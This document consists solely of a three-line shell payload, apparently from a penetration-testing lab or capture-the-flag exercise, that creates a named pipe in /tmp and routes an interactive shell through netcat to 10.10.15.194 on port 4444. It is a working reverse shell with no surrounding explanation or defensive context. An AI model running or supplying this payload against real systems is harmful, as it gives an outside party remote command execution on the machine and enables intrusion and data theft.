rm /tmp/f
mkfifo /tmp/f
cat /tmp/f | sh -i 2>&1 | nc 10.10.15.194 4444 > /tmp/f

